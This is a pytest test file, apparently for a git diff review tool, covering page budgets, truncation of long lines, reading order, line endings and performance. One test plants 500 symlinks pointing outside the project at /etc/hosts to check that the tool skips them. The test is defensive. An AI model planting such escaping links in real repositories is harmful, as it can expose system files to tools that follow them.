    assert len(first["not_shown"]) == 4 and first["gaps"][-1].endswith(" more gaps.") and first["impact"] and len(shop.parts()) == first["parts"] > 5


def test_an_error_is_no_longer_than_an_answer(shop):
    outside = git_out(shop.root, "hash-object", "-w", "--stdin", stdin="/etc/hosts").strip()
    git_out(shop.root, "update-index", "--add", "--index-info", stdin="".join(f"120000 {outside}\tlink-out-of-the-project-{number}\n" for number in range(500)))
    shop.record()
    code, report = shop.run("review-diff", "--target-dir", str(shop.root), "--base", "HEAD", "--head", "HEAD")
    assert code == 1 and report["error"].startswith("Comparison incomplete. Skipped link link-out-of-the-project-0.") and report["error"].endswith(" more gaps.")


def test_repeated_paths_in_findings_share_the_page_budget(forge):
    path = ("ü" * 90 + "/") * 10 + "shop.py"
    code = "".join(f"def buy{i}(item):\n    return item.price()\n" for i in range(5))
    guard = "    if not isinstance(item, Product):\n        raise TypeError\n"
    file = forge.reading_order.File(path, code.replace("    return", guard + "    return"), code)
    forge.review_diff._inspect(file)
    assert "4 more" in file.findings[0]["reason"]
    assert len(json.dumps([forge.reading_order.Piece(file, file.patch).shown(), file.findings])) <= 19_000


def test_a_long_guard_still_leaves_room_for_its_patch(shop):
    types = "".join(f"        Product{number},\n" for number in range(2000))
    shop.commit({"shop.py": f"def buy(item):\n    if not isinstance(item, (\n{types}    )):\n        raise TypeError\n    return item.price()\n"})
    shop.commit({"shop.py": "def buy(item):\n    return item.price()\n"})
    reports = shop.parts()
    assert len(reports) <= 4 and len(reports[0]["findings"]) == 1
    assert "-        Product1999," in patches(reports)["shop.py"]


def test_what_was_found_in_a_file_takes_room_in_its_part(shop):
    guard = "    if not isinstance(cart, list):\n        raise TypeError('list')\n"
    names = [f"src/{'long' * 20}_{number}.py" for number in range(60)]
    shop.commit({name: f"def total(cart):\n{guard}    return cart.copy()\n" for name in names})
    shop.commit({name: "def total(cart):\n    return cart.copy()\n" for name in names})
    reports = shop.parts()
    assert sum(len(report["findings"]) for report in reports) == 60 and max(len(json.dumps([report["files"], report["findings"]])) for report in reports) <= 19_000


def test_the_page_says_what_is_in_the_parts_and_where_the_patches_are(shop, forge, capsys):
    kit = "def kit():\n    return 1\n" + rows("# as", 9)
    shop.commit({"src/kit.py": kit, "src/app.py": "from src.kit import kit\n", "yarn.lock": "a\n", "src/long.py": "A = 1\n"})
    shop.commit({"src/kit.py": None, "src/new/kit.py": kit, "yarn.lock": "b\n", "src/long.py": rows("# is", 900)})
    assert forge.entrypoint.main(["review-diff", "--target-dir", str(shop.root), "--base", "HEAD~1", "--pretty"]) == 0
    page = capsys.readouterr().out.splitlines()
    assert page[1:6] == ["Review of 3 changed files, part 1 of 3", "In the parts · 1: imports to check, 1 file; 2-3: code, 1 file",
                         "Read in this order · src/new/kit.py (imports to check)", "Imports to check · src/kit.py in src/app.py:1",
                         "Not shown · 1 file written by a tool or taken from elsewhere, 2 lines: yarn.lock"]
    assert page[-1].startswith("The patches are in the JSON, without --pretty. The part after this one: ") and "--part 2" in page[-1]


def test_a_long_line_shows_what_a_reader_can_use(shop):
    prose, picture = "So it goes on. " * 300, "data:image/png;base64," + "iVBORw0KGgo" * 9000
    shop.commit({"docs/a.md": f"{prose}old\n" * 9, "src/a.css": f"a {{ background: url({picture}) }}\n", "docs/b.md": "As told, " * 2000 + "old\n", "data.json": "[" + "1," * 9000 + "1]\n"})
    shop.commit({"docs/a.md": f"{prose}old\n" * 8 + f"{prose}new\n", "src/a.css": f"b {{ background: url({picture}) }}\n", "docs/b.md": "As told, " * 2000 + "new\n",
                 "data.json": "[" + "1," * 9000 + "2]\n"})
    reports = shop.parts()
    found = patches(reports)
    assert found["docs/a.md"][-1] == f"+{prose}new" and reports[0]["not_shown"] == ["1 file written by a tool or taken from elsewhere, 2 lines: data.json"]
    assert found["src/a.css"][-1] == f"+b {{ background: url(data:image/png;base64,{picture[22:122]}… 98,900 more characters …) }}"
    assert found["docs/b.md"][-1] == "+" + ("As told, " * 111)[:999] + "… 17,004 more characters"


@pytest.mark.parametrize("name, text", [("old mac.py", "first\rsecond\rthird\r"), ("my file.py", "first\r\nsecond\r\nthird\r\n"), ("[slug]/übung.py", "first\nsecond\nthird\n"), ("a.py", "\ufefffirst\nsecond\nthird")])
def test_names_and_line_ends_of_every_system(shop, name, text):
    shop.commit({name: text})
    shop.commit({name: text.replace("second", "Zweite")})
    [file] = shop.review()["files"]
    assert file == {"path": name, "why": "code", "patch": "@@ -1,3 +1,3 @@\n first\n-second\n+Zweite\n third"}


def test_the_work_grows_with_the_change_alone(forge):
    """Where every second line changed, `difflib` takes half a minute for as many lines, and so does comparing each file with each."""
    order, begin = forge.reading_order, time.process_time()
    old = [f"was {number}" if number % 2 else f"same {number}" for number in range(32_000)]
    file = order.File("a.py", "\n".join(old), "\n".join(line.replace("was", "is") for line in old))
    assert sum(line.startswith("+") for line in file.patch) == 16_000
    gone = {f"old/{number}.py": LICENCE + "".join(f"value_{number}_{row} = {row}\n" for row in range(40)) for number in range(3000)}
    moves = order._moves(gone, {name.replace("old", "new"): text + "last = 1\n" for name, text in gone.items()})
    assert moves == {name.replace("old", "new"): name for name in gone}
    assert not order._weaker([order.File("Makefile", "", "test:\n" + "\tpytest\n" * 24_000, "A")])
    assert time.process_time() - begin < 12
